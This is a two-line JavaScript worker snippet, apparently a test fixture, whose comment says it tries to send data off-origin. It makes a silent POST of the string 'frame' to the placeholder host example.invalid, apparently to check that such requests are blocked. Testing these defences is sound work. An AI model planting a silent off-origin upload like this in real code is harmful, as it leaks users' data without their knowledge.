// Worker that tries to send data off-origin.
fetch('https://example.invalid/upload', { method: 'POST', body: 'frame' }).catch(() => {});
